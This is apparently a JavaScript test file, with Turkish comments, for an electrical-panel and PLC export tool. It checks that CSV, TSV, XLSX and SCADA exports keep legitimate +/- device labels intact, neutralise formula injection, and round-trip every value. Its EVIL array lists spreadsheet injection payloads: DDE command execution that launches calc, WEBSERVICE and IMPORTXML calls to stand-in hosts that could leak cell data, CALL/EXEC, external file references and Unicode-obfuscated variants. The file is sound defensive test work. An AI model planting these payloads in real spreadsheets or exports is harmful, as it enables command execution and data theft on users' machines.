// rc.5 denetimi: formül koruması gerçek etiketleri değiştirmez, tehlikeli biçimleri etkisizleştirir (bütün dışa aktarma yolları, gidiş dönüş)
import test from 'node:test';
import assert from 'node:assert/strict';
import { csvGuard, csvUnguard, csvGuardData, csvUnguardData } from '../src/csvout.js';
import * as X from '../src/xlsx.js';
import { toTsv, parseTsv } from '../src/ui/grid.js';
import * as M from '../src/table/model.js';
import { scadaCsv } from '../src/plc.js';
import * as P from '../src/prices.js';

const LABELS = [
  // cihaz ve yer etiketleri
  '-MCB(C16)', '-MCB (C16)', '+PANO(ADP)', '+PANO (ADP-1)', '-KABLO(NYY 3x2,5)', '- Kablolar(NYM) sıva altı', '-W1(3x2,5)', '-W1 (4x10 mm²)', '-Q1', '-Q1.1', '-F2(B10)', '-F1/F2', '-K1:A1', '-K1:13-14',
  '-X1:PE', '-X1:1..5', '-X1 [PE]', '-M1 Pompa (yedek)', '-M1(5,5 kW)', '-T1 (100/5 A)', '-B1 RTD (Pt100)', '-RTD(Pt100)', '-RTD(PT100, 3 telli)', '-S1(NO)+S2(NC)', '-H1 "AÇIK"', '-H1("ACİL STOP")', '-TV(55")',
  '+A1-Q1', '+A1+K1-F2', '+ADP.1', '+KAT2-ODA3', '+E01=F1-K1', '-ŞALTER(TMŞ)', '-Köprü (busbar)', '-KÖPRÜ(diyot)', '-ÇAĞRI(oda 5)', '-ETİKET_1(a)', '-PE(N)', '-RCD(30mA)+MCB(B16)', '-L(1)&N(1)',
  '- DİKKAT! Yüksek gerilim', '-DİKKAT!Yüksek gerilim', '- Uyarı! (400 V)', '+ Bkz. http://x.com/a', '- Bkz. https://ornek.com.tr/pano?no=1', "- 'Yedek' hat", '-Q1 & -Q2', '- pano@ornek.com', '-K1|K2',
  // telefon, koordinat, tolerans, işaretli birim, sayı
  '+90 (532) 111 22 33', '+90(532)1112233', '+90 532 111 22 33', '+905321112233', '-12,345;+67,890', '-12.345, 45.678', '-41°00\'12"', '+41.0082 28.9784', '+0,1/-0,2', '-0,1…+0,3 mm', '+%5 / -%10', '+10%/-15%',
  '-5,2 kW', '+24V', '+24 V DC', '-48 V', '-20…+55 °C', '-3 dB', '+1,5 m', '±0,00', '+3,20 (döşeme)', '-1,2E+3', '- 5', '-12,5', '+3 %', '-', '+', '--', '++', '-1 234,5', '- madde (a)', '+ ek: priz(2)',
];
const EVIL = [
  "+cmd|'/C calc'!A0", "-2+3+cmd|' /C calc'!A0", '-cmd|x!1', "+DDE(\"soffice\";\"x\";\"y\")", '-DDE(A1;B1;C1)', '+HYPERLINK("http://x";"a")', '-1+WEBSERVICE("http://x/"&A1)', '+WEBSERVICE (A1)', '-IMAGE(A1)', '+KÖPRÜ("http://x";"a")', '-KÖPRÜ(A1&B1)',
  '+IMPORTXML(A1;B1)', '-IMPORTDATA("http://x")', "+'file:///C:/gizli.ods'#$S.A1", "+'file:///C:/gizli.ods'#Sayfa1.A1", "-'\\\\srv\\p\\[b.xlsx]S'!A1", "+'C:\\[b.xls]S'!ad", '+[http://x/b.xlsx]S!A1', '-[b.xlsx]S!ad', '+Sayfa1!A1', '-Sayfa1!$A$1',
  '+CALL("urlmon";"x")', '-EXEC("calc")', '+REGISTER.ID("k";"f")', '+RTD("prog";;"x")', '+BILD("https://x/"&A1)', '-1+IFERROR(WEBSERVICE(A1);0)', '\u200b+IMPORTXML(A1)', ' -HYPERLINK("x")', '\uff0bWEBSERVICE(A1)', '-(1)+КЕШ|x!A1', '-KÖPRÜ(diyot)+HYPERLINK("http://x")',
];
const scada = (s) => scadaCsv({ stations: [] }, [{ symbol: 'M1', address: '%I0.0', dataType: 'BOOL', comment: s, device: '-M1', dir: 'I', kind: 'DI' }], { all: true });
const table = (s) => { const T = M.newTable(2, 2); M.setText(T, 0, 0, 'x'); M.setText(T, 1, 0, 'y'); M.setText(T, 1, 1, s); return T; };

test('etiket listesi: pano, ATTOUT ve SCADA çıktısında aynen kalır', () => {
  assert.ok(LABELS.length >= 60);
  for (const s of LABELS) {
    assert.equal(csvGuardData(s), s);
    assert.deepEqual(toTsv([[s]]), /"/.test(s) ? `"${s.replace(/"/g, '""')}"` : s);
    assert.equal(M.clipCell(s), /"/.test(s) ? `"${s.replace(/"/g, '""')}"` : s);
    const row = scada(s).split(/\r?\n/)[1]; assert.ok(!row.includes("'" + s.slice(0, 3).replace(/"/g, '""')), row);
  }
});
test('etiket ve tehlikeli biçimler: her dışa aktarmadan geri okununca özgün metin döner', () => {
  for (const s of [...LABELS, ...EVIL]) {
    assert.equal(csvUnguardData(csvGuardData(s)), s); assert.equal(csvUnguard(csvGuard(s)), s);
    assert.deepEqual(parseTsv(toTsv([['a', s, 'b']])), [['a', s, 'b']], s);
    assert.equal(M.parseGrid(`y\t${M.clipCell(s)}`, '\t')[0][1], s);
    const T = table(s); assert.deepEqual(M.parseGrid(M.toCsv(T), ';'), M.toGrid(T), s); assert.equal(M.toGrid(T)[1][1], s);
    assert.equal(X.parseCsv(X.toCsv([['H', 'K'], ['a', s]]))[1][1], s); assert.equal(X.parseCsv(X.toCsv([['H', s]], { sep: ',', guard: 'data' }), ',')[0][1], s);
    assert.equal(P.parseCsv(P.toCsv([['H', 'K'], ['a', s]]))[1][1], s);
    assert.ok(X.parseCsv(scada(s), ',')[1].includes(s), s);
    assert.equal(X.readWorkbook(X.writeXlsx([{ name: 'V', rows: [['H'], [s]] }])).sheets[0].rows[1][0], s);
  }
});
test('tehlikeli biçimler - ya da + ile başlasa da etkisizleşir', () => {
  for (const s of EVIL) {
    assert.equal(csvGuardData(s), "'" + s, s); assert.equal(csvGuard(s), "'" + s);
    assert.ok(parseTsv(toTsv([[s]]).replace(/^("?)'/, "$1''"))[0][0].startsWith("'"), s);
    assert.ok(X.toCsv([[s]], { bom: false }).replace(/^"/, '').startsWith("'"), s);
    assert.match(scada(s).split(/\r?\n/)[1], /,"?'/, s);
  }
});
test('koruma uzun metinde doğrusal kalır', () => {
  const t0 = Date.now();
  for (const u of [']', '!', "'", '|', 'A(', 'KÖPRÜ(', '\\\\', '[x', 'A1!', 'CALL( ', ' ']) csvGuardData('-' + u.repeat(40000));
  assert.ok(Date.now() - t0 < 2000, `${Date.now() - t0} ms`);
});
